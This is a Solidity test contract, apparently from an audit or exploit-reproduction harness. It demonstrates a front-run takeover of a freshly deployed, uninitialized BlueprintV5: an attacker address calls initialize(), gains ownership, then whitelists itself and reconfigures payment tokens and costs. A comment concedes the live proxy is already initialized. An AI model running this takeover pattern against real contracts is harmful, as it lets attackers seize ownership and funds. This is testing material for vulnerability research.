// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_230_L10b1_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address attacker = address(0xBEEF);

        // The deployed proxy is already initialized (reinitializer(5) blocks re-init).
        // Closest reachable variant of the claimed root cause: a freshly deployed
        // BlueprintV5 (new proxy / implementation) whose initialize() has not yet
        // been called can be seized by any external caller.
        BlueprintV5 fresh = new BlueprintV5();

        bool ok = _bypass("initialize", address(fresh), abi.encodeCall(BlueprintV5.initialize, ()));
        assertTrue(ok, "attacker could not initialize fresh contract");

        assertEq(fresh.owner(), attacker, "attacker did not gain ownership");

        vm.startPrank(attacker);
        address[] memory wl = new address[](1);
        wl[0] = attacker;
        fresh.setWhitelistAddresses(wl);
        fresh.addPaymentAddress(address(mockToken));
        fresh.setCreateAgentTokenCost(address(mockToken), 1);
        vm.stopPrank();

        assertTrue(fresh.isWhitelistUser(attacker), "attacker whitelist not set");
        assertTrue(fresh.paymentAddressEnableMp(address(mockToken)), "attacker payment config not set");
        assertEq(fresh.paymentOpCostMp(address(mockToken), fresh.CREATE_AGENT_OP()), 1, "cost not set");
    }
}
